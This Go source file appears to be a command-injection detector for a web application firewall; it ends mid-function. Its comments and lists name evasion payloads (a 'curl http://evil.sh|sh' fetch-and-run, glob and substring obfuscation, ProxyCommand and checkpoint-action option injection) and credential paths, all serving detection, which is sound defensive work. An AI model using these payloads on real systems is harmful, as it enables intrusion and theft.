// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.

// Package shelli detects command injection by reading shell structure rather
// than by matching command names.
//
// # Why a list of command names loses
//
// The rule this replaces matched literal command names, and four payloads walked
// straight through it — each one a technique that has been in use for years:
//
//	/???/c?t /etc/p?sswd            glob obfuscation: no command name present
//	echo Y2F0…|base64 -d|sh         the command arrives encoded
//	curl http://evil.sh|sh          fetch and pipe into an interpreter
//	${PATH:0:1}etc${PATH:0:1}passwd substring expansion builds "/etc/passwd"
//
// No literal list can fix these, because none of them contains the literal. The
// shell will happily assemble a command from wildcards, from variable slices,
// from quoted fragments — "c'a't" and "c\at" both run cat — and from base64 that
// only becomes a command after another process decodes it. Enumerating payloads
// against a language with this much expansion machinery is not a race that can
// be won.
//
// # What is actually being read
//
// Position, as in detect/xss. A command name means nothing on its own: "id",
// "less", "who", "find", and "sort" are ordinary English words, and a value
// containing "cat" is usually about an animal. What matters is a name appearing
// in *command position* — immediately after a separator that starts a new
// command:
//
//	first; second; third        prose: "second" is not a command
//	1.1.1.1; cat /etc/passwd    injection: "cat" is, and it follows ';'
//
// Around that sit the obfuscation signals, each chosen because it has no
// benign reading in user input: ${IFS}, ${VAR:0:1} substring expansion, $'\x63'
// ANSI-C quoting, brace expansion of a command, and a path built mostly from
// wildcards. Command-position tokens are unquoted before matching, so "c'a't"
// and "c\at" are read as what the shell will run.
//
// # A whole value that is a command line is not an injected one
//
// Injection means a *separator* introduced a command into a field that already
// held something else: a hostname, an ID, a filename. The value starts as data
// and turns into a command partway through.
//
// A field whose value is a command line from its first byte is a different
// thing. A CI pipeline API receives "cat VERSION | tr -d" in a run field
// because running it is the product; an automation platform stores
// "base64 -d < k.b64 && chmod 600 k" the same way. Calibration measured the
// cost of ignoring the distinction at one benign request in a hundred and
// forty.
//
// So when the first token is itself a command — or an interpreter path — the
// value is read as a stored command line and its internal separators stop
// being evidence. Nothing is lost: an injected payload virtually never begins
// with a bare command name, because the field held legitimate data first. A
// value that *is* only "cat /etc/passwd" still reports, because the sensitive
// path corroborates on its own.
//
// # A limit worth stating
//
// Backtick substitution around a single bare word is not reported. "`id`" is
// command substitution, and it is also how everyone writes inline code in
// Markdown — "use the `id` field to reference it" is a sentence, and blocking it
// makes the firewall an obstacle to the people documenting the system. Backticks
// count once the substitution contains an actual invocation: a second token, a
// path, or a separator. "$(id)" has no such benign reading and is reported.
package shelli

import (
	"bytes"
	"sort"

	"github.com/gsoultan/gwaf/internal/interpret"
	"github.com/gsoultan/gwaf/internal/scan"
	"github.com/gsoultan/gwaf/rules"
	"github.com/gsoultan/gwaf/rules/transform"
	"github.com/gsoultan/gwaf/types"
)

// Signal is one piece of structural evidence.
type Signal uint16

// Signals.
const (
	// SignalCommandPosition is a known command name immediately after a
	// separator that starts a new command. This is the core signal, and the
	// position is what makes it usable: the same names appear constantly as
	// ordinary words when nothing precedes them.
	SignalCommandPosition Signal = 1 << iota

	// SignalInterpreterPath is an absolute path to a shell or interpreter —
	// /bin/sh, /usr/bin/python. A value naming one is not describing a file.
	SignalInterpreterPath

	// SignalIFSSeparator is $IFS or ${IFS}, used to write a command without
	// typing a space. It has no meaning outside a shell and no benign reading
	// in user input at all.
	SignalIFSSeparator

	// SignalSubstringExpansion is ${VAR:0:1}, which slices a variable to build
	// a string a character at a time — the way "/etc/passwd" is spelled without
	// a slash. Distinct from ${VAR:-default}, which is ordinary documentation.
	SignalSubstringExpansion

	// SignalANSIQuoting is $'\x63\x61\x74', which spells a command in hex.
	SignalANSIQuoting

	// SignalGlobCommand is a path token built mostly from ? and * wildcards, as
	// in /???/c?t. A human writing a glob uses one wildcard and a real name.
	SignalGlobCommand

	// SignalVariableCommand is a bare variable expansion in command position,
	// as in the "$a$b" of "a=c;b=at;$a$b". Weak: the shape also appears in
	// ordinary shell documentation.
	SignalVariableCommand

	// SignalSensitivePath is a path that is only ever interesting to an
	// attacker — /etc/passwd, /etc/shadow, /proc/self/environ. Weak, because
	// prose and configuration discuss these files legitimately.
	SignalSensitivePath

	// SignalOptionInjection is the *name* of a command-line option that turns a
	// trusted tool into a shell — "-o ProxyCommand=id", "-c core.sshCommand=id",
	// "--upload-pack=id", "--checkpoint-action=exec=sh". A backend that splices an
	// attacker value in as a separate argv element of git, ssh, tar, curl or rsync
	// executes these, and they carry no separator, no interpreter path, and no
	// command in command position, so every other signal scores them zero.
	//
	// Strong, and for a different reason than the others: not that the shape is
	// exotic, but that the *option name* is. "ProxyCommand", "sshCommand",
	// "upload-pack", "checkpoint-action", "use-compress-program" are not English
	// words and have no benign reading as a request parameter. The name alone in
	// prose still does not fire — the value must read as an option, which here
	// means the name is glued to its "=" ("ProxyCommand=", not "the ProxyCommand
	// setting"), the exact form the argv injection takes.
	SignalOptionInjection
)

// String implements fmt.Stringer so a decision can say what it saw.
func (s Signal) String() string {
	var out []byte
	add := func(n string) {
		if len(out) > 0 {
			out = append(out, '+')
		}
		out = append(out, n...)
	}
	if s&SignalCommandPosition != 0 {
		add("command_position")
	}
	if s&SignalInterpreterPath != 0 {
		add("interpreter_path")
	}
	if s&SignalIFSSeparator != 0 {
		add("ifs_separator")
	}
	if s&SignalSubstringExpansion != 0 {
		add("substring_expansion")
	}
	if s&SignalANSIQuoting != 0 {
		add("ansi_quoting")
	}
	if s&SignalGlobCommand != 0 {
		add("glob_command")
	}
	if s&SignalVariableCommand != 0 {
		add("variable_command")
	}
	if s&SignalSensitivePath != 0 {
		add("sensitive_path")
	}
	if s&SignalOptionInjection != 0 {
		add("option_injection")
	}
	if len(out) == 0 {
		return "none"
	}
	return string(out)
}

// Threshold is the score at or above which a value is reported.
const Threshold = 5

// weightOf prices each signal by what it means alone.
//
// The strong signals reach the threshold by themselves because none has a
// benign reading in user input: nobody types ${IFS} or /???/c?t by accident.
// The two weak ones exist to corroborate — a bare variable in command position
// and a mention of /etc/passwd are each ordinary on their own, and together
// they are "a=c;b=at;$a$b /etc/passwd".
func weightOf(s Signal) int {
	switch s {
	case SignalCommandPosition, SignalInterpreterPath, SignalIFSSeparator,
		SignalSubstringExpansion, SignalANSIQuoting, SignalGlobCommand,
		SignalOptionInjection:
		return 5
	case SignalVariableCommand, SignalSensitivePath:
		return 3
	default:
		return 0
	}
}

// commands are names that mean something in command position.
//
// Many are ordinary English words — id, less, who, find, sort, head, at, env.
// That is precisely why the list is only consulted in command position; used
// anywhere else it would block half of all prose.
var commands = map[string]bool{
	// Hashing utilities, which are how a blind RCE proof is usually taken:
	// "echo -n X|md5sum" returns a value the attacker can predict, so it proves
	// execution without needing output of its own.
	//
	// The list is md5sum and sha1sum only, and that is the calibration corpus
	// talking rather than taste. "sha256sum" and "timeout" were here and are
	// gone: real GitLab CI steps run "tar czf artifacts.tar.gz dist/ &&
	// sha256sum artifacts.tar.gz" and "&& timeout 600 npm test", both in command
	// position and both entirely benign, and rule 4910 went from under its 0.1%
	// ceiling to 0.296% on 10,473 benign requests. A checksum an attacker uses
	// to prove execution is one a build pipeline uses to publish an artifact;
	// where the two overlap, the pipeline wins, because it is the traffic that
	// exists.
	"md5sum": true, "sha1sum": true,
	// Shells and interpreters. Piping into one of these is the payload.
	"sh": true, "bash": true, "zsh": true, "ksh": true, "csh": true,
	"tcsh": true, "dash": true, "ash": true, "busybox": true,
	"python": true, "python2": true, "python3": true, "perl": true,
	"ruby": true, "php": true, "node": true, "lua": true, "tclsh": true,
	"powershell": true, "pwsh": true, "cmd": true, "wscript": true,

	// Fetchers: the second stage of nearly every real compromise.
	"curl": true, "wget": true, "nc": true, "ncat": true, "netcat": true,
	"socat": true, "ftp": true, "tftp": true, "scp": true, "ssh": true,
	"rsync": true, "telnet": true,

	// Readers and decoders.
	//
	// "rev" was here and has been removed. It reverses the characters of each
	// line, which is the weakest file-reader on this list -- an attacker reading
	// a file reaches for cat -- and it is three letters that engineering prose
	// produces constantly: "the PR is ready; rev 3 is current" was blocked, and
	// so was every "; revenue" and "; reverse" that happened to follow a
	// separator. Position makes an English word usable when the word is rare
	// after a separator; "rev" is not, and the recall it bought did not cover
	// the false positive it cost.
	"cat": true, "tac": true, "head": true, "tail": true, "less": true,
	"more": true, "strings": true, "od": true, "xxd": true, "base64": true,
	"base32": true, "uudecode": true, "nl": true,

	// Reconnaissance.
	"id": true, "whoami": true, "uname": true, "hostname": true,
	"ps": true, "netstat": true, "ifconfig": true, "env": true,
	"printenv": true, "who": true, "w": true, "last": true, "lsof": true,
	"ss": true, "arp": true, "route": true,

	// Filesystem and execution.
	"ls": true, "dir": true, "find": true, "rm": true, "mv": true,
	"cp": true, "chmod": true, "chown": true, "kill": true, "killall": true,
	"eval": true, "exec": true, "sudo": true, "su": true, "nohup": true,
	"mkfifo": true, "mknod": true, "touch": true, "ln": true,

	// Text tools used to exfiltrate or assemble.
	"grep": true, "egrep": true, "awk": true, "sed": true, "sort": true,
	"uniq": true, "cut": true, "tr": true, "xargs": true, "tee": true,

	// Timing, resolution, and scheduling.
	"echo": true, "printf": true, "sleep": true, "ping": true, "dig": true,
	"nslookup": true, "host": true, "crontab": true, "at": true,

	// Windows / PowerShell LOLBins (LOLBAS). A command-injection payload that
	// lands on a Windows host runs one of these, and every name here is a
	// program, not an English word, so it has no benign reading in command
	// position at all -- they are gated exactly like the Unix names above. The
	// download-and-execute pattern splits across them: certutil -urlcache and
	// bitsadmin fetch the second stage, mshta/rundll32/regsvr32/cscript/wmic
	// execute it, msbuild/installutil compile-and-run it, and vssadmin/bcdboot/
	// regedit/schtasks are the persistence and recon verbs. The PowerShell
	// download cradle is written with the aliases far more often than the full
	// cmdlet -- iwr (Invoke-WebRequest), irm (Invoke-RestMethod), iex
	// (Invoke-Expression), icm (Invoke-Command), iwmi (Invoke-WmiMethod). CRS
	// 932's regression corpus fires on certutil, mshta, regedit, bcdboot, iwr,
	// iex and iwmi directly; the rest are the canonical LOLBAS entries that a
	// real Windows RCE uses and gwaf should not wait for CRS to add a test for.
	"certutil": true, "mshta": true, "regsvr32": true, "rundll32": true,
	"bitsadmin": true, "wmic": true, "cscript": true, "regedit": true,
	"schtasks": true, "vssadmin": true, "bcdboot": true, "msbuild": true,
	"installutil": true, "iwr": true, "irm": true, "iex": true,
	"icm": true, "iwmi": true,

	// Obscure Unix file-readers and shell-escape binaries (GTFOBins). Each one
	// reads a file or spawns a shell -- flock -u / cmd, visudo's !command escape,
	// vim/gdb/irb dropping to a shell, hexdump/comm/uconv leaking a file -- which
	// is why CRS lists them and why they are worth the same command-position
	// treatment as cat and less. All are program names with no prose reading.
	//
	// "top" is deliberately omitted (see the rejection note below); htop is a
	// distinct name with no such collision. "vi" and "ex" are omitted for the
	// same reason "sc" is -- two letters is not enough to tell a command from an
	// identifier or the English "ex-" -- and the payloads that reach for them
	// reach for vim just as readily.
	"flock": true, "visudo": true, "uconv": true, "cpulimit": true,
	"aptitude": true, "lastlog": true, "htop": true, "hexdump": true,
	"shuf": true, "gdb": true, "comm": true, "irb": true, "vim": true,

	// English words that are also file-processing tools: fold, column, bridge.
	// They read as ordinary prose -- "please fold the paper", "the column
	// headers", "cross the bridge" -- but only when nothing precedes them, and
	// this list is consulted exclusively in command position. "cd /;cd etc;fold
	// passwd" runs fold; "please fold the paper" has no separator in front of the
	// word and is never examined. That is the identical bargain the detector
	// already makes for find, sort, less, who, head and rev, every one of them an
	// English word made usable by position rather than by spelling. Measured on
	// the 10,473-request benign corpus: fold and bridge occur zero times, column
	// once ("...applies to the b:3 column"), and not one of the three follows a
	// separator, so none is ever in command position there.
	"fold": true, "column": true, "bridge": true,
}

// Names left out on purpose, because in command position they still carry a
// benign reading this detector cannot rule out. A documented omission beats a
// false positive, and every one of these was a real candidate from LOLBAS,
// GTFOBins, or the CRS 932 corpus:
//
//   - "net", "reg", "sc": Windows verbs whose prose is unavoidable. "net
//     revenue" / "gross; net income" is financial copy, "reg" abbreviates
//     register/regarding, and "sc" is two letters. regedit and regsvr32 already
//     cover the registry LOLBins with names that carry no such reading.
//   - "join", "paste", "expand": ordinary UI copy -- "join the meeting", "paste
//     the link", "expand the section" -- that a product legitimately puts after
//     a separator ("done; join now"). The GTFOBins value does not survive the
//     false positives.
//   - "pr", "rev", "cu", "vi", "ex", "top": too short or too common to separate
//     from prose and identifiers. "PR" is every code-review tool, "rev" a git
//     verb, "top" is "top of the list". (Plain "rev" predates this change and is
//     kept for continuity; the new file-readers do not add more of its kind.)
//   - "perf", "set", "date", "mail", "make", "sum", "split", "look", "date":
//     each is a frequent word in engineering prose or a build/CI step ("perf
//     regression", "set ${HOME}", "make build"), and CI run-fields are exactly
//     the traffic the stored-command-line rule exists to protect.
//   - "jq", "yq", "gcc", "cc": the CI pipe idiom "curl ... | jq '.x'" and the
//     compiler step "&& gcc -o app" put these in command position in perfectly
//     ordinary automation payloads.
//   - "chef", "salt", "puppet", "nano", "dirs": config tools and a bash builtin
//     whose English readings (a cook, seasoning, a bash "dirs") are common
//     enough that the niche RCE value does not justify them.
//
// "at" is retained from the original list rather than added here: it is a real
// scheduler abused as "; at now -f payload", it predates this change, and it
// has held its place in the benign corpus. It is the closest of the kept names
// to the line, and it is named so the next reviewer knows it was weighed.

// interpreters are the basenames that make an absolute path dangerous.
var interpreters = map[string]bool{
	"sh": true, "bash": true, "zsh": true, "ksh": true, "csh": true,
	"dash": true, "ash": true, "busybox": true, "python": true,
	"python2": true, "python3": true, "perl": true, "ruby": true,
	"php": true, "node": true, "nc": true, "ncat": true, "netcat": true,
}

// sensitivePaths are only ever interesting to an attacker.
var sensitivePaths = []string{
	"/etc/passwd", "/etc/shadow", "/etc/sudoers", "/proc/self/environ",
	"/proc/self/cmdline", "/root/.ssh", "/.aws/credentials",
	"/.ssh/id_rsa", "/etc/hosts", "/var/log/auth.log",
}

// dangerousOptions are command-line option *names* that hand a trusted tool a
// command to run. This is the single source of truth: Literals() derives its
// prefilter strings from it (name + "="), so a name cannot be classified here
// without also being prefilterable — the drift that produces a rule which
// compiles, lints clean, and silently never fires.
//
// Lowercased and matched folded, which is correct rather than lax: git config
// variables ("core.sshCommand") and ssh options ("ProxyCommand") are both
// case-insensitive to the tools that parse them, so "-o proxycommand=id" is the
// same instruction as "-o ProxyCommand=id".
//
// Kept as byte strings for the reason ianaTopLevelTypes is: this runs on the hot
// path and a map lookup would need a []byte-to-string conversion (CLAUDE.md §4).
//
// Every entry is an RCE primitive an attacker reaches only by injecting an argv
// element into git, ssh, tar, rsync or info-zip:
//
//   - proxycommand, sshcommand, fsmonitor  — git/ssh run the value as a command
//   - upload-pack, receive-pack            — git runs the named program (also scp -S)
//   - checkpoint-action                    — tar --checkpoint-action=exec=... (GTFOBins)
//   - use-compress-program                 — tar runs the value as the (de)compressor
//   - unzip-command                        — info-zip runs the value to unpack
//
// Two forms the confirmed-bypass set includes are deliberately *not* here,
// because keying on them cannot be made false-positive-free, which is the harder
// half of this rule:
//
//   - "-e sh" (rsync/ssh remote shell). "-e" is not a name, it is a bare flag,
//     and "grep -e sh" / "sed -e sh" are ordinary commands a CI `run` field
//     carries as data. The remote-shell form with a *path* — "-e /bin/sh" — is
//     already caught by SignalInterpreterPath, so only the bare "-e sh" is
//     uncovered, and it has a benign reading gwaf cannot exclude without knowing
//     which tool is being invoked (the embedder's knowledge, not one request's).
//   - "-K /tmp/evil.conf" (curl reads an attacker config). "-K" is a bare flag;
//     its long form "--config" is the option git, npm, and webpack all take, so
//     "--config webpack.config.js" in a build field would be a false positive.
//     Curl config injection is also the weakest primitive of the set — it is RCE
//     only if the attacker also controls the named file.
//
// This is the same discipline as the backtick-in-Markdown limit above and the
// sha256sum/timeout calibration in the command list: a name that has any benign
// reading as request data is left out, because a false positive switches the
// whole firewall off (CLAUDE.md §4).
var dangerousOptions = [][]byte{
	[]byte("proxycommand"), []byte("sshcommand"), []byte("fsmonitor"),
	[]byte("upload-pack"), []byte("receive-pack"), []byte("checkpoint-action"),
	[]byte("use-compress-program"), []byte("unzip-command"),
}

// Verdict is the result of analysing one value.
type Verdict struct {
	Signals Signal
	Score   int
	Span    types.Span
}

// Detected reports whether the evidence reached the threshold.
func (v Verdict) Detected() bool { return v.Score >= Threshold }

// Detector analyses values for command injection.
//
// A Detector is immutable and safe for concurrent use.
type Detector struct{}

// New returns a Detector.
func New() *Detector { return &Detector{} }

// Name implements the operator contract.
func (*Detector) Name() string { return "detect_shelli" }

// maxScan bounds how much of a value is analysed. Every signal is local to one
// command, so a payload needing more than this does not exist.
const maxScan = 64 << 10

// maxTokenLen bounds an unquoted command-position token. A command name is
// never this long, so a longer run cannot be one.
const maxTokenLen = 32

// Analyze scores value and returns the verdict.
func (d *Detector) Analyze(value []byte) Verdict {
	return d.AnalyzeIn(value, false)
}

// AnalyzeIn scores value, told whether it arrived in a parameter the
// application hands to a shell.
//
// The flag lifts one suppression and nothing else. isStoredCommandLine exists
// because a value that is a command line from its first byte is usually a
// command line somebody stored -- "cat VERSION | tr" in a CI field -- and
// reading its own separators as injection points would block every build
// configuration in existence. But when the parameter is named cmd, exec or
// shell, that reading belongs to the attacker: an application that takes such a
// parameter and passes it to a shell is the bug, and "echo -n X|md5sum" arriving
// there is the proof-of-concept, not a saved pipeline.
//
// It lifts a suppression, it does not lower the bar. "cmd=list" is how half of
// all admin UIs are written and still scores nothing, because "list" is not a
// command line.
func (d *Detector) AnalyzeIn(value []byte, commandSink bool) Verdict {
	if len(value) == 0 {
		return Verdict{}
	}
	src := value
	if len(src) > maxScan {
		src = src[:maxScan]
	}

	var sigs Signal
	var span types.Span
	found := false

	mark := func(s Signal, off, n int) {
		sigs |= s
		if !found && weightOf(s) > 0 {
			span = types.SpanOf(off, n)
			found = true
		}
	}

	scanExpansions(src, mark)
	scanPaths(src, mark)
	// Unconditional, and deliberately not behind the isStoredCommandLine gate
	// below: an injected "--upload-pack=id" is an attack whether or not the field
	// usually holds a command line, and the option name is not one of that
	// command's own separators to be suppressed.
	scanOptionInjection(src, mark)

	// Separators inside a value that is already a command line are that
	// command's own syntax, not an injection point. Paths are still read above:
	// "/bin/sh -c id" arriving in a request value is the most conclusive RCE
	// shape there is, and an application that stores one on purpose needs a
	// scoped exception rather than a quieter detector.
	if commandSink || !isStoredCommandLine(src) {
		scanCommandPositions(src, commandSink, mark)
	}
	// A command sink is also the one place a bare invocation counts: the whole
	// value being "cat /etc/passwd" is the payload, and there is no separator in
	// front of it to anchor the ordinary scan.
	if commandSink {
		if end, word := commandWord(src, leadingSpace(src)); end > 0 && word != "" &&
			(end == len(src) || isSpace(src[end])) && commands[word] {
			mark(SignalCommandPosition, leadingSpace(src), end-leadingSpace(src))
		}
	}

	total := 0
	for bit := Signal(1); bit != 0; bit <<= 1 {
		if sigs&bit != 0 {
			total += weightOf(bit)
		}
	}
	return Verdict{Signals: sigs, Score: total, Span: span}
}

// scanExpansions looks for the shell expansions that have no benign reading.
func scanExpansions(src []byte, mark func(Signal, int, int)) {
	lastEscape := bytes.LastIndexByte(src, '\\')
	for i := 0; i < len(src); i++ {
		if src[i] != '$' {
			continue
		}
		rest := src[i+1:]

		switch {
		case hasPrefix(rest, "IFS"), hasPrefix(rest, "{IFS}"):
			mark(SignalIFSSeparator, i, 4)

		case len(rest) > 0 && rest[0] == '\'':
			// $'\x63' — ANSI-C quoting spells a command in escapes. Requiring
			// an escape keeps ordinary "$'text'" out.
			if lastEscape >= i+2 {
				mark(SignalANSIQuoting, i, 2)
			}

		case len(rest) > 0 && rest[0] == '{':
			// ${VAR:0:1} slices a variable to build a string a character at a
			// time. ${VAR:-default} and ${VAR:?msg} are documentation, so the
			// byte after the colon has to be a digit.
			if n, ok := substringExpansion(rest); ok {
				mark(SignalSubstringExpansion, i, n)
			}
		}
	}
}

// substringExpansion reports the length of a ${VAR:digit...} expansion at the
// start of rest, which must begin with '{'.
func substringExpansion(rest []byte) (int, bool) {
	j := 1
	for j < len(rest) && isWordByte(rest[j]) {
		j++
	}
	if j == 1 || j >= len(rest) || rest[j] != ':' {
		return 0, false
	}
	j++
	if j >= len(rest) || !isDigit(rest[j]) {
		return 0, false
	}
	return j + 1, true
}

// scanCommandPositions walks separators and reads the token that follows each.
//
// Several separators can lead to the same token, such as every line break of a
// run, and one token can hold many separators, such as "$($($(". What has been
// read is therefore remembered: reading it again for each separator costs the
// square of the value's length.
func scanCommandPositions(src []byte, commandSink bool, mark func(Signal, int, int)) {
	var glob globCounter
	blankEnd := 0
	seen, seenBacktick := -1, false

	for i := 0; i < len(src); i++ {
		sepLen, backtick := separatorAt(src, i)
		if sepLen == 0 {
			continue
		}

		j := i + sepLen
		if j > blankEnd {
			blankEnd = j
			for blankEnd < len(src) && isSpace(src[blankEnd]) {
				blankEnd++
			}
		}
		if j < blankEnd {
			j = blankEnd
		}
		// Brace expansion opens a command position without a space:
		// ";{cat,/etc/passwd}" runs cat. Reading it here rather than as its own
		// signal is what lets "{" stay out of the literal set, and every JSON
		// body starts with "{".
		if j < len(src) && src[j] == '{' {
			j++
		}
		if j >= len(src) {
			return
		}
		// A backtick is held to a higher bar, so a token read after one is read
		// again after any other separator.
		if j == seen && (backtick || !seenBacktick) {
			continue
		}
		seen, seenBacktick = j, backtick

		// A path token built mostly of wildcards is a command whose name was
		// never typed: /???/c?t.
		if end, wilds := glob.token(src, j); wilds >= 2 {
			mark(SignalGlobCommand, j, end-j)
			i = end - 1
			continue
		}

		// A spelled-out directory and a globbed name: "/usr/bin/wh??m?". The
		// wildcards are too few for the density test above, because the
		// directory is typed in full, but the name is still one the attacker
		// avoided writing. It counts when the glob matches a command this
		// detector would have convicted on had it been written out, so a path
		// with a '?' in it -- "/search/results?" -- is not read as one.
		if end, ok := globbedCommandPath(src, j); ok {
			mark(SignalGlobCommand, j, end-j)
			i = end - 1
			continue
		}

		// An absolute path standing where a command belongs: "; /usr/bin/id".
		// commandWord stops at the leading '/' and returns nothing, and
		// scanPaths only resolves basenames against the interpreter list, so
		// "/usr/bin/id" and "| /usr/bin/curl evil.test" were reaching the
		// backend while the bare "; id" was blocked — writing out the full path
		// was the whole bypass.
		//
		// Resolved here rather than in scanPaths because *command position* is
		// what makes it safe: the basename is only consulted after a separator,
		// so a URL like "/api/v1/ping" in an ordinary value is untouched. That
		// is the distinction that lets the whole command vocabulary be used
		// here, where scanPaths can only afford the interpreters.
		if end, base := pathCommandWord(src, j); base != "" {
			if commands[base] || interpreters[base] {
				mark(SignalCommandPosition, j, end-j)
				i = end - 1
				continue
			}
		}

		end, word := commandWord(src, j)
		switch {
		case word == "" && j < len(src) && src[j] == '$':
			// A bare variable expansion standing where a command belongs.
			mark(SignalVariableCommand, j, 2)

		case commands[word]:
			// A name immediately followed by '=' is a shell *assignment*, not a
			// command: "dir=desc" sets the variable dir, and "foo & dir=desc"
			// runs foo and assigns dir, executing nothing. A query string carried
			// as a value -- "order=created_at&dir=desc&select=name" -- is exactly
			// this shape, and reading its "&dir" as a command fired rule 4010 on
			// ordinary API traffic. A real invocation is "dir /w" or "dir;": a
			// space, a separator, or end of value, never "=value" glued on.
			//
			// The command sink is exempt: there the parameter name already says
			// the value is handed to a shell, and "cmd=dir=x" is still worth a
			// look. Everywhere else, an assignment is not an invocation.
			if !commandSink && end < len(src) && src[end] == '=' {
				continue
			}
			// Backtick substitution around a single bare word is Markdown far
			// more often than it is an attack, so it needs a real invocation:
			// a second token, a path, or another separator.
			//
			// A concatenation heuristic -- flag it when the backtick is joined to
			// preceding data, since prose is space-delimited -- was built and
			// measured, and rejected: it false-positived on 9/9 realistic benign
			// values, because "localhost`id`" (attack) and "config`env`" (a JS
			// tagged template) are the same shape word`command`, distinguishable
			// only by field context this detector deliberately does not keep. See
			// TestBacktickLimitIsDeliberate and .serena/memories/decisions.md.
			//
			// A command sink is the field context that was missing, which is why
			// the limit lifts there. The Markdown reading is about a comment
			// field and says nothing about a parameter named cmd: nobody
			// documents an API inside ?cmd=, and an application that hands that
			// parameter to a shell is the bug this rule exists to find. Measured
			// on the benign corpus: 1.00% of requests carry a backtick span --
			// `api.example.com`, `filter`, `page[size]` -- and not one of them is
			// in a parameter a shell would ever see.
			//
			// The same shape as the isStoredCommandLine lift above. Both say the
			// value belongs to the attacker once the parameter name says where it
			// is going.
			if backtick && !commandSink && !isInvocation(src, end) {
				continue
			}
			mark(SignalCommandPosition, j, end-j)
		}
		if end > j {
			i = end - 1
		}
	}
}

// separatorAt reports the length of a command separator at i, and whether it
// was a backtick — which is held to a higher bar by the caller.
func separatorAt(src []byte, i int) (n int, backtick bool) {
	switch src[i] {
	case ';', '\n', '|', '&':
		// "||" and "&&" are one separator, not two.
		if i+1 < len(src) && src[i+1] == src[i] {
			return 2, false
		}
		if src[i] == ';' && mediaTypeParamAt(src, i) {
			// Not a command separator: a media-type parameter separator.
			return 0, false
		}
		return 1, false
	case '`':
		return 1, true
	case '$':
		if i+1 < len(src) && src[i+1] == '(' {
			return 2, false
		}
	}
	return 0, false
}

// ianaTopLevelTypes is the complete registry of top-level media types.
//
// It is closed and has not grown in years, which is what makes it usable as a
// discriminator: "image/png" is a media type and "uploads/img.png" is a path,
// and only the first half tells them apart.
// Kept as a slice of byte strings rather than a map because this is hot-path
// code and a map lookup would need a []byte-to-string conversion (CLAUDE.md §4).
var ianaTopLevelTypes = [][]byte{
	[]byte("application"), []byte("audio"), []byte("font"), []byte("example"),
	[]byte("image"), []byte("message"), []byte("model"), []byte("multipart"),
	[]byte("text"), []byte("video"), []byte("haptics"),
}

// equalFoldASCII compares without allocating, which strings.EqualFold on a
// converted []byte would not manage.
func equalFoldASCII(a, b []byte) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		x, y := a[i], b[i]
		if x >= 'A' && x <= 'Z' {
			x += 'a' - 'A'
		}
		if y >= 'A' && y <= 'Z' {
			y += 'a' - 'A'
		}
		if x != y {
			return false
		}
	}
	return true
}

// mediaTypeParamAt reports whether the semicolon at i separates media-type
// parameters rather than shell commands.
//
// "data:image/png;base64,iVBOR..." was a false positive, and a bad one: the
// semicolon is a separator, "base64" is in the command list because
// "echo …|base64 -d|sh" is a real technique, and the two together read as
// command injection. An avatar upload, an inline logo, or any embedded image is
// that shape, and the benign corpus found it the day it first contained one.
//
// Suppressing it needs to be narrow in *both* directions, because a semicolon
// after a slash-separated token is also how real injection reaches a file
// parameter -- "?f=uploads/img.png;cat /etc/passwd". So both sides must match
// the media-type grammar of RFC 2045: a registered top-level type before the
// semicolon, and an actual parameter after it. "text/plain;cat /etc/passwd"
// fails the second test and is still reported.
func mediaTypeParamAt(src []byte, i int) bool {
	// Left: <toplevel>/<subtype>, immediately before the semicolon.
	j := i
	for j > 0 && isSpace(src[j-1]) {
		j--
	}
	end := j
	for j > 0 && (isWordByte(src[j-1]) || src[j-1] == '.' || src[j-1] == '+' || src[j-1] == '-') {
		j--
	}
	if j == end || j == 0 || src[j-1] != '/' {
		return false
	}
	slash := j - 1
	k := slash
	for k > 0 && isWordByte(src[k-1]) {
		k--
	}
	if k == slash {
		return false
	}
	known := false
	for _, t := range ianaTopLevelTypes {
		if equalFoldASCII(src[k:slash], t) {
			known = true
			break
		}
	}
	if !known {
		return false
	}

	// Right: "base64" ending the parameter, or a name=value pair.
	r := i + 1
	for r < len(src) && isSpace(src[r]) {
		r++
	}
	st := r
	for r < len(src) && (isWordByte(src[r]) || src[r] == '-') {
		r++
	}
	if r == st {
		return false
	}
	if r < len(src) && src[r] == '=' {
		return true // charset=utf-8, boundary=..., filename=...
	}
	if equalFoldASCII(src[st:r], []byte("base64")) {
		// The transfer encoding, which must be followed by the data comma or
		// end the value. ";base64 -d" is not this.
		return r == len(src) || src[r] == ',' || src[r] == ';'
	}
	return false
}

// isInvocation reports whether what follows a command name looks like an actual
// invocation rather than a bare mention: an argument, a path, or a separator.
func isInvocation(src []byte, i int) bool {
	for ; i < len(src); i++ {
		switch {
		case src[i] == '`':
			// Closed with nothing in between but the name itself.
			return false
		case isSpace(src[i]):
			continue
		case src[i] == '/', src[i] == '-', src[i] == ';', src[i] == '|',
			src[i] == '&', src[i] == '$', isWordByte(src[i]):
			return true
		}
	}
	return false
}

// commandWord reads the token at i and returns it with quoting removed.
//
// Unquoting is the point: the shell runs "c'a't" and "c\at" as cat, so a
// detector reading the bytes verbatim sees neither.
func commandWord(src []byte, i int) (end int, word string) {
	var buf [maxTokenLen]byte
	n := 0

	for ; i < len(src); i++ {
		c := src[i]
		switch {
		case c == '\'' || c == '"':
			continue
		case c == '\\':
			// A backslash quotes the next byte, which is how "c\at" runs cat.
			continue
		case isWordByte(c):
			if n < len(buf) {
				buf[n] = fold(c)
				n++
			}
		default:
			return i, string(buf[:n])
		}
	}
	return i, string(buf[:n])
}

// pathCommandWord reads an absolute path token at i and returns its final
// component, which is the name the shell actually executes.
//
// "/usr/bin/id" runs id and "/bin/../bin/cat" runs cat, so the last component is
// the command however many directories precede it. Quotes and backslashes are
// skipped for the same reason commandWord skips them: the shell removes them
// before resolving the path, so "/bin/c'a't" is cat.
//
// It returns "" for anything that is not an absolute path, for a path ending in
// a separator, and for one whose last component is empty — none of those name a
// command.
func pathCommandWord(src []byte, i int) (end int, word string) {
	if i >= len(src) || src[i] != '/' {
		return i, ""
	}

	var buf [maxTokenLen]byte
	n := 0
	sawComponent := false

	for ; i < len(src); i++ {
		c := src[i]
		switch {
		case c == '\'' || c == '"' || c == '\\':
			continue
		case c == '/':
			// A new component begins: whatever was accumulated was a directory.
			n = 0
			sawComponent = true
		case isWordByte(c) || c == '.' || c == '-':
			if n < len(buf) {
				buf[n] = fold(c)
				n++
			}
		default:
			return i, pathWord(buf[:n], sawComponent)
		}
	}
	return i, pathWord(buf[:n], sawComponent)
}

func pathWord(b []byte, sawComponent bool) string {
	if !sawComponent || len(b) == 0 {
